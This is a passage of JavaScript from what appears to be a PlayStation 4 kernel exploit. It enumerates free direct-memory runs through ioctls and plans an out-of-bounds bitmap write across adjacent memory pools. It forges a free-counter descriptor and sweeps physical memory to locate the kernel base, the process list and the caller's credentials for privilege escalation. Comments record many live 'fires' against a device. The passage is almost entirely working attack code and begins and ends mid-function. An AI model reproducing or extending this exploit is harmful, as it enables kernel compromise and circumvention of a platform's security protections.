  // Measured block by block, read-only, over 0xe00..0x15ff: the truth was FOUR
  // runs -- 0xea0+416, 0x1043+6, 0x104a+54, 0x12fb+517, 993 free blocks -- while
  // the old walk reported ONE, 0x12fb+517, and then ENOMEM. It advanced `start`
  // past each answer, so everything BELOW the largest run was invisible for
  // good. Fire AH halted on that lie with a 54-block run free inside the prime
  // window. End bound 0x50 shows the same ordering: 0x50000+704 then
  // 0x60002+702, largest first, and the low runs never appear at all.
  //
  // So: BISECT. Query a range, record the run it returns, then recurse on the
  // part below it and the part above it. Costs ~2n+1 ioctls for n runs.
  CK("MAP", "enumerating free dmem runs by bisection (largest-first ioctl)");
  var runs = [], WL = [[0x000000, 0x040000]], guard = 0;   // blocks, pa 0x20..0x24
  while (WL.length > 0 && guard < 300 && runs.length < 64) {
    guard++;
    var seg = WL.pop();
    if (seg[1] - seg[0] < 1) continue;
    var sA = paOf(seg[0]), eA = paOf(seg[1]);
    var q0 = dq(sA.lo, sA.hi, eA.lo, eA.hi, 0x10000);
    if (q0.rc !== 0 || q0.nblk === 0) continue;
    if (q0.blk < seg[0] || (q0.blk + q0.nblk) > seg[1]) continue;
    runs.push({ blk: h32(q0.blk), pa: q0.pa, nblk: q0.nblk, _lo: q0.blk });
    WL.push([seg[0], q0.blk]);
    WL.push([q0.blk + q0.nblk, seg[1]]);
  }
  runs.sort(function(a, b){ return a._lo - b._lo; });
  r.E_map = { method: "bisection", ioctls: guard, n_runs: runs.length,
    runs: runs, truncated: runs.length >= 64 || guard >= 300,
    why: "0xC0208016 answers with the LARGEST free run in [start,end), so a "
       + "forward walk hides every run below it" };
  if (!runs.length) { CK("HALT", "no free dmem run");
    callAddr(WANT[6].addr, dfd); r.HALTED = "no free dmem run"; return r; }
  var R0 = parseInt(runs[0].blk, 16), RN = runs[0].nblk;
  var _tot = 0, _big = 0;
  for (var rt = 0; rt < runs.length; rt++) {
    _tot += runs[rt].nblk;
    if (runs[rt].nblk > _big) _big = runs[rt].nblk;
  }
  r.E_map.total_free = _tot; r.E_map.largest = _big;
  CK("MAP-OK", runs.length + " runs, " + _tot + " blocks free, largest " + _big
     + "; lowest " + h32(R0) + "+" + RN + " ("
     + runs.map(function(x){ return x.blk + "+" + x.nblk; }).join(" ") + ")");

  // idxA = 0x17BF + q must land in island 2 (idx 0x1800..0x180A), so q is
  // clamped to 0x41..0x4B at BOTH ends.
  // ================= RECON, AND THE 16 GiB UNLOCK ==================
  // Fire Y's aim was built on PRE-REBOOT evidence. Fire W found DMAP pointers
  // at physical 94..124 MiB; the box has rebooted since, and Fire Y swept
  // 94..105 MiB densely and measured ZERO 0xffffe8ac halves in 11.875 MiB,
  // one coincidental 64-bit authid match (uid 0x7, cred+0x60 = 0x0 -> rejected
  // by the field check) and one 32-bit ELF (EI_CLASS 1, e_machine 0x667).
  // Physical layout is PER BOOT. So: find the kernel in THIS boot first.
  //
  // ⭐ And the 246 MiB ceiling was never structural. It came from W importing
  // NSWEEP+1 REAL blocks: their bits sit in bitmap B too, so every forged leaf
  // bit had to be in a strictly lower leaf qword or tzcnt would hand out a real
  // DMEM block instead. Fire T measured the way out -- W imports ONE block and
  // the blockpool mmap BORROWS it (0x1,0,0,0 -> 0x0,0,0,0x1), leaving bitmap B
  // with NO real set bit at all, so tzcnt has nothing to prefer and forged bit
  // position stops mattering. The real bound is then W's own object:
  //     leaf qword k   -> W+0x8278 + k*8        < 0x10480  =>  k < 4160
  //     lvl1 0x1000+k>>6 -> W+0x10278 + (k>>6)*8 < 0x10480  =>  k < 4160
  //     lvl2 bit k>>6                            <= 63      =>  k < 4096
  // => k <= 4095, desc <= 262143, physical <= 16 GiB. The whole address space.
  //
  // Fire T's ENOMEM is not evidence against this: its order was 655 THEN W
  // import+mmap, so the borrow ate its single FORGED bit. Here the import and
  // mmap come first, as in every fire since V.
  var RECON = true;
  // SPACING and DESCSTEP are NOT constants -- they are chosen together with
  // NSWEEP below so the swept BAND stays ~255 MiB whatever the DMEM map allows.
  // Every probe burns one bit, and 0x10000/bit means a bigger SPACING wastes a
  // whole leaf qword per probe: at 4 MiB each probe needs its own lvl1 bit too
  // (NEED 599 for 256 probes), at 1 MiB four probes share one leaf qword
  // (NEED 404). Same band, 2x the density, 195 fewer blocks.
  // PHYS0 is the aimed band base. Fire AG swept 0..255 MiB at 0.5 MiB and
  // measured 488 of 512 pages EMPTY in their first 1 KiB; the 24 populated
  // ones cluster at 0..5.5 MiB and then 82..132.5 MiB -- which is the same
  // kernel-heap band Fire X found (94..124 MiB). So the memory is there and
  // the aim was never the problem: the DETECTOR was looking for 0xffffe8ac,
  // LAST BOOT's DMAP base. This fire aims INSIDE the measured band of THIS
  // boot (no reboot: the map is still live) and reads the whole page.
  var PHYS0 = 0x5200000;
  var SPACING = 0x10000;                    // contiguous, one block per probe
  var DESCSTEP = (SPACING / 0x10000) >>> 0;
  var DESC0 = ((PHYS0 + 0x10000) >>> 16) >>> 0;   // physical = (desc<<16)-0x10000
  function _descOf(n){ return (DESC0 + n * DESCSTEP) >>> 0; }
  function _physOf(n){ return PHYS0 + n * SPACING; }
  var IDX_FB = 0x17BA;                      // -> W+0x48, whose high dword is freeB
  function _ncnt(o){ var n = 0; for (var zz in o) n++; return n; }
  var BIGVA = 0x8000000;
  var RUNS = [];
  for (var rr = 0; rr < runs.length; rr++)
    RUNS.push({ lo: parseInt(runs[rr].blk, 16), n: runs[rr].nblk });
  function rFree(b, n){            // [b, b+n) entirely inside one measured run
    for (var rj = 0; rj < RUNS.length; rj++)
      if (b >= RUNS[rj].lo && (b + n) <= (RUNS[rj].lo + RUNS[rj].n)) return true;
    return false;
  }
  // Gate-region free map for the extended (Pro) planner. The old code asked
  // ONE ioctl for the largest free run in 0x60000..0x300000, which on a PS4
  // Pro returned 0x60000+704 and hid every other free run. Enumerate the whole
  // STRUCTURAL gate range instead: Jg = (0x17BF+q)*64 + bit with q in
  // 0x001..0xFFF (q is capped at 0xFFF by V's bitmap-A leaf object, 0x70..0x8070),
  // bit 1..53, i.e. 0x5F001 (q=1) through 0x9EFB5 (q=0xFFF, bit 53). Runs are
  // found with the same largest-first bisection proven for the low DMEM map,
  // and only when the primary search fails (so working Fat/Slim boots pay
  // zero extra ioctls).
  var GATE_RUNS = null;
  function gateRuns(){
    if (GATE_RUNS !== null) return GATE_RUNS;
    GATE_RUNS = [];
    var WLg = [[0x5F000, 0x9EFC0]], guardg = 0;
    while (WLg.length > 0 && guardg < 600 && GATE_RUNS.length < 128) {
      guardg++;
      var sg = WLg.pop();
      if (sg[1] - sg[0] < 1) continue;
      var sAg = paOf(sg[0]), eAg = paOf(sg[1]);
      var qg = dq(sAg.lo, sAg.hi, eAg.lo, eAg.hi, 0x10000);
      if (qg.rc !== 0 || qg.nblk === 0) continue;
      if (qg.blk < sg[0] || (qg.blk + qg.nblk) > sg[1]) continue;
      GATE_RUNS.push({ lo: qg.blk, n: qg.nblk, hi: qg.blk + qg.nblk - 1 });
      WLg.push([sg[0], qg.blk]);
      WLg.push([qg.blk + qg.nblk, sg[1]]);
    }
    GATE_RUNS.sort(function(a, b){ return a.lo - b.lo; });
    r.E_gate_runs = { range: [h32(0x5F000), h32(0x9EFBF)], ioctls: guardg,
      n_runs: GATE_RUNS.length, runs: GATE_RUNS.map(function(x){
        return { blk: h32(x.lo), nblk: x.n }; }),
      truncated: GATE_RUNS.length >= 128 || guardg >= 600 };
    CK("GATE-RUNS", GATE_RUNS.length + " runs in 0x5f000..0x9efbf: "
       + GATE_RUNS.map(function(x){ return h32(x.lo) + "+" + x.n; }).join(" "));
    return GATE_RUNS;
  }
  function gateFree(b){
    var gr = gateRuns();
    for (var gi = 0; gi < gr.length; gi++)
      if (b >= gr[gi].lo && b <= gr[gi].hi) return true;
    return false;
  }
  // ---- MULTI-SLAB GATE GEOMETRY (Pro fallback) --------------------------
  // A's OOB leaf write lands on V's bitmap-A leaf qword q only when the
  // distance from A to V is k * 0x14000 (k = SLABS), with k-1 dummy pools
  // kept open between A and V. Then W is still opened right after V, so
  // W == V+0x14000 and the V->W triple/655 path is unchanged.
  //     idxA = k*0x2800 - 0x1041 + q
  //     Jg   = idxA*64 + (bo+1) = Z + (0xA0000*k - 0x41040 + 1)
  // For k=1 this reduces to the proven Jg = Z + 0x5EFC1. On a Pro boot the
  // low free runs (0x43..0x5f, 0x1ae0..0x253f) make k=1 Jg land outside the
  // measured gate run 0x60000..0x602bf; k=2..5 translate the same Z into
  // higher block windows (up to the 0x300000 = 192 GiB DMEM ceiling), where
  // single free blocks can still exist. Only read-only bisection is used;
  // the same live jFree confirmation guards every chosen plan.
  var MAX_SLABS = 5, BLK_MAX = 0x300000;
  var GATE_RUNS_K = {};
  function slabOffK(k){ return ((0xA0000 * k) - 0x41040 + 1) >>> 0; }
  function gateRunsK(k){
    if (GATE_RUNS_K[k]) return GATE_RUNS_K[k];
    var off = slabOffK(k), res = [], WLk = [], guardk = 0;
    for (var riK = 0; riK < RUNS.length; riK++) {
      var loJ = RUNS[riK].lo + off;
      var hiJ = RUNS[riK].lo + RUNS[riK].n + off;   // exclusive
      if (loJ < 0 || hiJ <= loJ) continue;
      if (hiJ > BLK_MAX) hiJ = BLK_MAX;
      if (loJ >= hiJ) continue;
      WLk.push([loJ, hiJ]);
    }
    while (WLk.length > 0 && guardk < 300 && res.length < 128) {
      guardk++;
      var sk = WLk.pop();
      if (sk[1] - sk[0] < 1) continue;
      var sAk = paOf(sk[0]), eAk = paOf(sk[1]);
      var qk = dq(sAk.lo, sAk.hi, eAk.lo, eAk.hi, 0x10000);
      if (qk.rc !== 0 || qk.nblk === 0) continue;
      if (qk.blk < sk[0] || (qk.blk + qk.nblk) > sk[1]) continue;
      res.push({ lo: qk.blk, n: qk.nblk, hi: qk.blk + qk.nblk - 1 });
      WLk.push([sk[0], qk.blk]);
      WLk.push([qk.blk + qk.nblk, sk[1]]);
    }
    res.sort(function(a, b){ return a.lo - b.lo; });
    GATE_RUNS_K[k] = res;
    r["E_gate_runs_k" + k] = { offset: h32(off), ioctls: guardk,
      n_runs: res.length,
      runs: res.map(function(x){ return { blk: h32(x.lo), nblk: x.n }; }),
      truncated: res.length >= 128 || guardk >= 300 };
    CK("GATE-RUNS-K", "k=" + k + " off=" + h32(off) + " " + res.length
       + " runs: " + (res.length ? res.slice(0, 12).map(function(x){
           return h32(x.lo) + "+" + x.n; }).join(" ")
           + (res.length > 12 ? ",+" : "") : "none"));
    return res;
  }
  function gateFreeK(k, b){
    var grk = gateRunsK(k);
    for (var gik = 0; gik < grk.length; gik++)
      if (b >= grk[gik].lo && b <= grk[gik].hi) return true;
    return false;
  }

  // ======= THE SWEEP SIZE IS ADAPTIVE, SO A REBOOT IS NEVER WASTED ========
  // Fire AA needs NEED consecutive free blocks, and NEED grows with the sweep:
  // 512 probes want 1115, which the last fresh boot's 1632-block run would hold
  // but a 623-block one would not. Rather than halt and burn the window, the
  // preflight walks the sweep size down until a plan fits the free map the
  // device actually reports, and records every size it tried.
  // ===== THE q WINDOW IS DERIVED, NOT 0x41..0x4B =========================
  // Fire AC halted with q=null on free runs [0xea0 +416] and [0x14c2 +62]:
  // run 1 ends at 0x103f, ONE block short of 0x1040, and run 2 starts at
  // 0x14c2 -- so the hardcoded window 0x41..0x4B (prime in 0x1040..0x12ff)
  // had nothing free in it, while 148 blocks still fitted. The ceiling was
  // conventional. Only two quantities actually depend on q:
  //
  //  1. the GATE IMPORT's own seeder path. imp(Afd, Jg, 1) with Jg = idxA*64+b
  //     makes 8262CBB0 write leaf at A+0x8278+idxA*8, lvl1 at
  //     A+0x8278+(0x1000+(idxA>>6))*8 and lvl2 at A+0x8278+0x1040*8. For EVERY
  //     idxA in 0x1800..0x183F, idxA>>6 == 0x60, so lvl1 lands at A+0x10578
  //     and lvl2 at A+0x10478 -- the exact two addresses every proven fire
  //     wrote (Fire L, Fire X). Above 0x183F the lvl1 address moves.
  //  2. V's own bitmap-A tree path for leaf qword q: lvl1 qword 0x1000+(q>>6),
  //     lvl2 bit q>>6. For every q in 0x40..0x7F that is qword 0x1001, bit 1 --
  //     identical to the proven q = 0x41.
  //
  // Intersecting the two gives q in 0x41..0x7F, i.e. idxA in 0x1800..0x183E,
  // which strictly CONTAINS the proven 0x41..0x4B and keeps both tree paths
  // byte-identical. f2_gate_lvl1_path and f2_vtree_path assert exactly this.
  // ===== Q_HI IS DERIVED FROM THE GATE REGION, MEASURED LIVE =============
  // Fire AE widened this window to 0x41..0x7F on a correct derivation and the
  // device confirmed every field of the plan -- then halted, because all 51
  // candidate gate blocks 0x60483..0x604B5 answered rc -1 errno 12. A
  // read-only recon found why: EVERY fire's run enumeration passed end bound
  // 0x2400000000, the first 16 GiB of a 192 GiB window, so the region the gate
  // actually lives in (pa hi = 0x26, DMEM offset 24 GiB) had never been
  // enumerated once. Raising the bound to 0x50 gives:
  //     blk 0x50000  nblk 704   (44 MiB)
  //     blk 0x60002  nblk 702   (43 MiB)   <-- the gate region, ends 0x602BF
  // and Jg = idxA*64 + bit with idxA = 0x17BF + q, bit = bo+1 in 1..53, so
  // q = 0x4B lands at 0x60283 (inside) and q = 0x4C at 0x602C3 (one block
  // past the end). The hardcoded 0x41..0x4B was a MEASUREMENT nobody had
  // taken. So it is taken here, every run, and the window computed from it.
  // The structural floor stays 0x41 independently: idxA>>6 must be 0x60 or
  // the gate's own lvl1 write moves off A+0x10578.
  var GRUN = null, Q_LO = 0x41, Q_HI = 0x4B;
  var _gq = dq(0x00000000, 0x26, 0x00000000, 0x50, 0x10000);
  if (_gq.rc === 0) {
    GRUN = { lo: _gq.blk, n: _gq.nblk, hi: (_gq.blk + _gq.nblk - 1) };
    var _qh = (((GRUN.hi - 53) >>> 6) - 0x17BF);     // worst-case bit 53
    var _ql = (((GRUN.lo - 1) >>> 6) - 0x17BF);      // best-case bit 1
    if (_ql > Q_LO) Q_LO = _ql;
    Q_HI = (_qh > 0x7F) ? 0x7F : _qh;                // 0x7F: q>>6 must stay 1
  }
  r.E_gate_region = GRUN === null
    ? { measured: false, why: "query at pa hi 0x26 failed, falling back to "
        + "the historical 0x41..0x4B", errno: _gq.errno }
    : { measured: true, first_free: h32(GRUN.lo), nblk: GRUN.n,
        last_free: h32(GRUN.hi), mib: Math.floor(GRUN.n / 16),
        Q_LO: h32(Q_LO), Q_HI: h32(Q_HI),
        Jg_lo: h32(((0x17BF + Q_LO) * 64 + 1) >>> 0),
        Jg_hi: h32(((0x17BF + Q_HI) * 64 + 53) >>> 0),
        prime_window: h32(Q_LO * 64) + ".." + h32(Q_HI * 64 + 63),
        note: "Jg = (0x17BF+q)*64 + bo + 1, bo in 0..52" };
  CK("GATE-REGION", GRUN === null ? "NOT MEASURED, using 0x41..0x4b"
     : ("free " + h32(GRUN.lo) + ".." + h32(GRUN.hi) + " (" + GRUN.n
        + " blocks) => q " + h32(Q_LO) + ".." + h32(Q_HI)
        + ", prime must be in " + h32(Q_LO * 64) + ".." + h32(Q_HI * 64 + 63)));
  if (Q_HI < Q_LO) { CK("HALT", "gate region cannot host any q");
    callAddr(WANT[6].addr, dfd);
    r.HALTED = "gate region cannot host any q -- NOTHING fired"; return r; }
  var NP = 1, IDX_CEIL = 0x17BF + Q_HI, IDX_FLOOR = 0x17BF + Q_LO;
  var q = -1, Z = -1, ORD0 = -1, SLABS = 1;
  var NEED = -1, NORD = -1, NFORGE_PLAN = -1, NDESC_PLAN = -1;
  var KMIN_FORGE = -1, KMAX_FORGE = -1, _kmaxF = -1, FB_LOG2 = -1, DESC_FB = 0;
  var _leaf0 = {}, _lv10 = {}, _lv20 = {}, NSWEEP = 0;
  // [NSWEEP, SPACING] -- each pair spans ~0..255 MiB, so a smaller DMEM map
  // costs DENSITY, never the band. Needs: 660 / 404 / 276 / 212 / 148 blocks.
  // Every pair spans ~0..255 MiB; a smaller DMEM map costs DENSITY, never the
  // band. Needs: 1172 / 660 / 404 / 276 / 212 / 148 blocks. A fresh boot's
  // 1632-block run reaches the 1024-probe plan -- 1024 x 64 KiB sampled out of
  // 256 MiB, four times Fire AC's density over the identical band.
  // [NSWEEP, SPACING, PHYS0] -- contiguous windows aimed at the populated
  // regions Fire AG measured THIS boot. Degrading tightens the window around
  // the strongest evidence (94..96 MiB, where Fire W found five DMAP pointers
  // in a row) instead of widening the spacing. NSWEEP stays a power of two so
  // one descriptor still forges freeB exactly.
  // ⭐ Fire AK aims EVERY plan at 0x5200000. Fire AJ measured the dense
  // pages there -- 0x5220000 0x5230000 0x5260000 0x5270000 0x5280000
  // 0x5290000 0x52c0000 0x52d0000 0x52e0000 all at 256/256 nonzero and
  // 2600..3900 DMAP qwords each -- and eight of its proc candidates
  // (0x52c8258 0x52c8cd8 0x52c9198 0x52ca558 0x52ed6e0 0x52f1c18
  // 0x52f2518 0x52f2760) are inside the first 4 MiB of it. Only ONE
  // confirmed proc is needed: p_list reaches every other one through the
  // 16-page window cache. So a small band is no longer a small result, and
  // the DMEM left after eight fires may only afford NSWEEP 64.
  var SWEEP_PLANS = [[256, 0x10000, 0x5200000],   // 82..98 MiB
                     [128, 0x10000, 0x5200000],   // 82..90 MiB
                     [ 64, 0x10000, 0x5200000],   // 82..86 MiB, 8 candidates
                     [ 32, 0x10000, 0x5200000]];  // 82..84 MiB
  var PLANTRY = [];
  for (var cI = 0; cI < SWEEP_PLANS.length && Z < 0; cI++) {
    NSWEEP   = SWEEP_PLANS[cI][0];
    SPACING  = SWEEP_PLANS[cI][1];
    PHYS0    = SWEEP_PLANS[cI][2];
    DESCSTEP = (SPACING / 0x10000) >>> 0;
    DESC0    = ((PHYS0 + 0x10000) >>> 16) >>> 0;
    _leaf0 = {}; _lv10 = {}; _lv20 = {};
  for (var _ai = 0; _ai < NSWEEP; _ai++) {
    var _ad = _descOf(_ai), _ak = _ad >>> 6;
    _leaf0[_ak + ":" + (_ad & 63)] = 1;
    _lv10[(0x1000 + (_ak >>> 6)) + ":" + (_ak & 63)] = 1;
    _lv20[(_ak >>> 6)] = 1;
  }
    _kmaxF = (_descOf(NSWEEP - 1) >>> 6);
  // ⭐⭐⭐ THE FREE-COUNTER FORGE -- the one descriptor Fire Z was missing.
  //
  // Fire Z imported ONE real block for W so bitmap B would hold no real set
  // bit, planted 256 forged leaf bits, and the 654 still answered
  // rc -1 errno 12 with W reading 0x0,0x0,0x0,0x1. So 82629CF0 gates on the
  // COUNTER, not on the bitmap, and 826289E0's bts never touches it.
  //
  // Reading 8262CBB0 settles where that counter is, instead of guessing. Its
  // 0x4010A802 arm copies out, in order:
  //     out[0] = *(DWORD *)(pool + 76)   = pool+0x4C   -> freeB
  //     out[1] = *(DWORD *)(pool + 72)   = pool+0x48   -> freeA
  //     out[2] = *(DWORD *)(pool + 84)   = pool+0x54   -> activeB
  //     out[3] = *(DWORD *)(pool + 80)   = pool+0x50   -> activeA
  // and activeB at pool+0x54 is independently confirmed by Fire S, which set
  // bit 63 of the qword at W+0x50 and measured activeB 0x0 -> 0x80000000 --
  // bit 63 of that qword IS bit 31 of the dword at 0x54.
  // The same function also shows why only a real import moves it:
  //     v15 = size >> 16;  *(DWORD *)(pool + 76) += v15;
  //
  // freeB therefore sits at pool+0x4C, the HIGH dword of the qword at
  // pool+0x48, and that qword is reachable by the very same bts:
  //     0x8278 + idx*8 - 0x14000 = 0x48  =>  idx = 0x17BA
  // so bit n of freeB is bit 32+n of that qword. W's freeB is 0 after the mmap
  // borrows its single real block, so one descriptor ORs in exactly NSWEEP.
    FB_LOG2 = -1;
  for (var _fb = 0; _fb < 31; _fb++) if ((1 << _fb) === NSWEEP) FB_LOG2 = _fb;
    DESC_FB = FB_LOG2 < 0 ? 0
              : ((0x10000000 | (IDX_FB << 6) | (32 + FB_LOG2)) >>> 0);
  r.E_freeB = { idx: h32(IDX_FB), lands: "W+0x48 (freeB is its high dword, +0x4C)",
    want_freeB: NSWEEP, log2: FB_LOG2, qword_bit: 32 + FB_LOG2,
    desc: h32(DESC_FB), bit23_clear: (DESC_FB & 0x800000) === 0,
    idx_roundtrip: ((DESC_FB >>> 6) & 0xFFFF) === IDX_FB,
    state_live: (DESC_FB & 0x30000000) === 0x10000000,
    source: "8262CBB0 arm 0x4010A802: out[0] = *(DWORD *)(pool+76)",
    note: "NSWEEP must be a power of two so a single bit makes freeB exact" };
  // one VA reservation big enough for V's NORD blocks and W's whole sweep
    NFORGE_PLAN = _ncnt(_leaf0) + _ncnt(_lv10) + _ncnt(_lv20);
    NDESC_PLAN = 48 + NFORGE_PLAN + 1;   // 48 wrap + forged tree + freeB
    KMIN_FORGE = DESC0 >>> 6;
    KMAX_FORGE = _kmaxF;
  r.E_aim = { mode: "RECON", spacing: h32(SPACING), n_sweep: NSWEEP,
    phys0: h32(PHYS0), desc0: h32(DESC0),
    span: h32(_physOf(0)) + " .. " + h32(_physOf(NSWEEP - 1)) + " ("
        + Math.floor(_physOf(0) / 1048576) + ".."
        + Math.floor(_physOf(NSWEEP - 1) / 1048576) + " MiB) at "
        + (SPACING / 1024) + " KiB spacing",
    desc0: h32(DESC0), desc_last: h32(_descOf(NSWEEP - 1)),
    forged_k: "0x0.." + h32(KMAX_FORGE),
    k_ceiling: "0xfff -- W object bound, = 16 GiB of physical reach",
    n_leaf: _ncnt(_leaf0), n_lvl1: _ncnt(_lv10), n_lvl2: _ncnt(_lv20),
    n_forge: NFORGE_PLAN, n_desc: NDESC_PLAN,
    w_real_blocks: 1,
    why: "the kernel image is 13.6 MiB of file-backed PT_LOAD mapped with 2 MiB "
       + "superpages, so ANY 2 MiB-aligned page of it matches a known 16-byte "
       + "prefix from kernel_1404.elf on disk. One hit gives the kernel's "
       + "PHYSICAL base exactly (probe_phys - delta) and with it the slide -- "
       + "after which allproc and our ucred are direct reads, with no search." };
  // NORD is NOT a hand-picked 280 any more: V has to hold at least as many
  // active blocks as the 655 walks descriptor slots.
    NORD = NDESC_PLAN + 8;   //
    //
    NEED = NP * NORD + 1 + 25;   // W takes ONE real block

  // ---- NEITHER Z NOR ORD0 IS A CONSTANT, and Fire X run 1 proved it ------
  // Run 1 halted with q=null on a free map of [0xea0 +468] and [0x1469 +151]:
  // 0x1074..0x1468 is held by eight fires' worth of pools that the
  // drain-before-close rule requires be left open, so the old hardcoded
  // Z = q*64+52 landed 12 blocks past the end of run 1 and the old
  // ORD0 = q*64+64 landed inside the held region for EVERY q in 0x41..0x4B.
  //
  // Reading the arming order shows neither constant carries a requirement:
  //   * Z only has to put 12 free blocks inside leaf qword q, and the OOB bit
  //     (Z+1) has to be LOWER in that qword than the legitimate prime bit
  //     (Z+9), because V's tzcnt descent takes the lowest set bit and we need
  //     it to take the forged one. The offset of the span inside the qword is
  //     free. (f3_qword and f5_prime_hi are exactly these two conditions.)
  //   * ORD0 feeds V's bitmap B through a SEPARATE import, and that bitmap
  //     index is ABSOLUTE: J = (pa - 0x2000000000) >> 16, with pool_lo fixed
  //     at pool creation by 82628050 -- measured, not taken from the first
  //     import -- so ORD0 below Z cannot make the index negative. It only has
  //     to be NEED free blocks that do not overlap Z..Z+11.
  // The proven above-the-qword position is still tried first.
    r.E_search = { runs_used: RUNS.length, need: NEED, tried: [], chosen: null };
    for (var qc = Q_LO; qc <= Q_HI && Z < 0; qc++) {
      if ((0x17BF + qc) > IDX_CEIL) break;
      if ((0x17BF + qc) < IDX_FLOOR) continue;
      for (var bo = 0; bo <= 52 && Z < 0; bo++) {
        var zc = qc * 64 + bo;
        if ((zc + 11) > (qc * 64 + 63)) break;
        if (zc < R0) continue;
        if (!rFree(zc, 12)) continue;
        // The gate block is PART OF THE PLAN. Jg = idxA*64 + bo + 1 and the
        // gate region was enumerated live above, so this is pure arithmetic --
        // no ioctl inside the search. An offline simulation of the fresh-boot
        // map showed why it matters: q = 0x41 with bo = 0 puts Jg at 0x60001
        // and the measured free run starts at 0x60002, so the obvious plan is
        // one block short and would have burned the reboot on f7_any_gate.
        if (GRUN !== null) {
          var _jgc = (((0x17BF + qc) * 64) + ((zc + 1) & 63)) >>> 0;
          if (_jgc < GRUN.lo || _jgc > GRUN.hi) continue;
        }
        // ⭐ PROTECT THE PRIME WINDOW. Q_LO*64..Q_HI*64+63 is the ONLY place a
        // prime can live, it is ~700 blocks wide, and a fire needs 12 of them --
        // yet Fire AG spent 634 of them on V's ordinary import because the
        // "proven position" q*64+64 is tried first. ORD0 below the prime is
        // proven safe (Fire X run 2 fired with ORD0 = 0xea0 < Z = 0x1050; the
        // bitmap-B index is ABSOLUTE, J = (pa - pool_lo) >> 16, pool_lo fixed at
        // pool creation by 82628050). So every run start AND every run's
        // top-NEED slot is offered, ordered so placements that miss the prime
        // window come first. That is what turns one fire per boot into several.
        var PW_LO = Q_LO * 64, PW_HI = Q_HI * 64 + 63;
        var candRaw = [];
        for (var cr0 = 0; cr0 < RUNS.length; cr0++) {
          candRaw.push(RUNS[cr0].lo);
          if (RUNS[cr0].n > NEED) candRaw.push(RUNS[cr0].lo + RUNS[cr0].n - NEED);
        }
        candRaw.push(qc * 64 + 64);
        var cand = [], candLate = [];
        for (var cr1 = 0; cr1 < candRaw.length; cr1++) {
          var cv = candRaw[cr1];
          if (cv < 0) continue;
          var cvs = (cv < R0) ? R0 : cv;
          if ((cvs + NEED) <= PW_LO || cvs > PW_HI) cand.push(cv);
          else candLate.push(cv);
        }
        for (var cr2 = 0; cr2 < candLate.length; cr2++) cand.push(candLate[cr2]);
        for (var ci = 0; ci < cand.length && Z < 0; ci++) {
          var o0c = cand[ci];
          if (o0c < 0) continue;
          if (o0c < R0) o0c = R0;
          if (!((o0c + NEED) <= zc || o0c > (zc + 11))) continue;
          if (!rFree(o0c, NEED)) continue;
          r.E_search.chosen = { q: h32(qc), Z: h32(zc), bit_off: bo,
            ORD0: h32(o0c), Vord_end: h32(o0c + NORD - 1),
            Jw: h32(o0c + NORD), prime_bit: (zc + 9) & 63, oob_bit: (zc + 1) & 63,
            from: ((o0c + NEED) <= PW_LO || o0c > PW_HI)
                  ? ("outside the prime window (cand " + ci + ")")
                  : ("INSIDE the prime window (cand " + ci + ") -- no other fit"),
            spares_prime_window: ((o0c + NEED) <= PW_LO || o0c > PW_HI) };
          q = qc; Z = zc; ORD0 = o0c;
        }
        if (Z < 0) r.E_search.tried.push(h32(zc));
      }
    }
    // ---- EXTENDED / PRO FALLBACK --------------------------------------
    // The primary search above only offers q inside Q_LO..Q_HI derived from
    // the single largest free gate run, and requires the gate block inside
    // that run. A PS4 Pro boot reported free runs 0x43+29 and 0x1ae0+2656 on
    // the low map and one gate run 0x60000..0x602bf: prime blocks for the
    // proven-safe q window 0x41..0x7f DO exist (q=0x6b..0x7f, blocks
    // 0x1ae0..0x1fff) but their Jg lands at 0x60a81..0x60fb5, outside the
    // largest run. So only when the primary search found nothing, enumerate
    // ALL gate runs in 0x5f000..0x63000 and search the real free map, trying
    // the proven-safe q window first, then the structurally safe extended
    // q 0x01..0x40 / 0x80..0xff. Every chosen plan still goes through the
    // same live jFree confirmation and the same assertion gate below.
    var _fbMode = null;
    if (Z < 0) {
      gateRuns();
      var _fbSearch = function(qLoF, qHiF, tier, kSlab){
        for (var qf = qLoF; qf <= qHiF && Z < 0; qf++) {
          var qBaseF = qf * 64;
          for (var rf = 0; rf < RUNS.length && Z < 0; rf++) {
            var rloF = RUNS[rf].lo, rhiF = RUNS[rf].lo + RUNS[rf].n - 1;
            var bLoF = Math.max(0, Math.max(rloF - qBaseF, R0 - qBaseF));
            var bHiF = Math.min(52, rhiF - 11 - qBaseF);
            for (var bf = bLoF; bf <= bHiF && Z < 0; bf++) {
              var zf = qBaseF + bf;
              if (!rFree(zf, 12)) continue;
              var jgf = (((0x2800 * kSlab - 0x1041 + qf) * 64) + bf + 1) >>> 0;
              if (jgf >= BLK_MAX) continue;
              if (kSlab === 1) {
                if (!gateFree(jgf)) continue;
              } else {
                if (!gateFreeK(kSlab, jgf)) continue;
              }
              if (!jFree(jgf)) continue;
              var PWLf = Q_LO * 64, PWHf = Q_HI * 64 + 63;
              var candRawF = [];
              for (var crf = 0; crf < RUNS.length; crf++) {
                candRawF.push(RUNS[crf].lo);
                if (RUNS[crf].n > NEED)
                  candRawF.push(RUNS[crf].lo + RUNS[crf].n - NEED);
              }
              candRawF.push(qf * 64 + 64);
              var candF = [], candLateF = [];
              for (var c1f = 0; c1f < candRawF.length; c1f++) {
                var cvf = candRawF[c1f];
                if (cvf < 0) continue;
                var cvsF = (cvf < R0) ? R0 : cvf;
                if ((cvsF + NEED) <= PWLf || cvsF > PWHf) candF.push(cvf);
                else candLateF.push(cvf);
              }
              for (var c2f = 0; c2f < candLateF.length; c2f++)
                candF.push(candLateF[c2f]);
              for (var cif = 0; cif < candF.length && Z < 0; cif++) {
                var o0f = candF[cif];
                if (o0f < 0) continue;
                if (o0f < R0) o0f = R0;
                if (!((o0f + NEED) <= zf || o0f > (zf + 11))) continue;
                if (!rFree(o0f, NEED)) continue;
                r.E_search.chosen = { q: h32(qf), Z: h32(zf), bit_off: bf,
                  ORD0: h32(o0f), Vord_end: h32(o0f + NORD - 1),
                  Jw: h32(o0f + NORD), prime_bit: (zf + 9) & 63,
                  oob_bit: (zf + 1) & 63, Jgate: h32(jgf),
                  slabs: kSlab, tier: tier,
                  from: ((o0f + NEED) <= PWLf || o0f > PWHf)
                    ? ("fallback " + tier + " outside original prime window")
                    : ("fallback " + tier + " inside original prime window") };
                q = qf; Z = zf; ORD0 = o0f; _fbMode = tier; SLABS = kSlab;
              }
            }
          }
        }
      };
      _fbSearch(0x41, 0x7F, "q0x41-0x7f", 1);
      if (Z < 0) {
        _fbSearch(0x01, 0x40, "q0x01-0x40", 1);
        if (Z < 0) _fbSearch(0x80, 0xFFF, "q0x80-0xfff", 1);
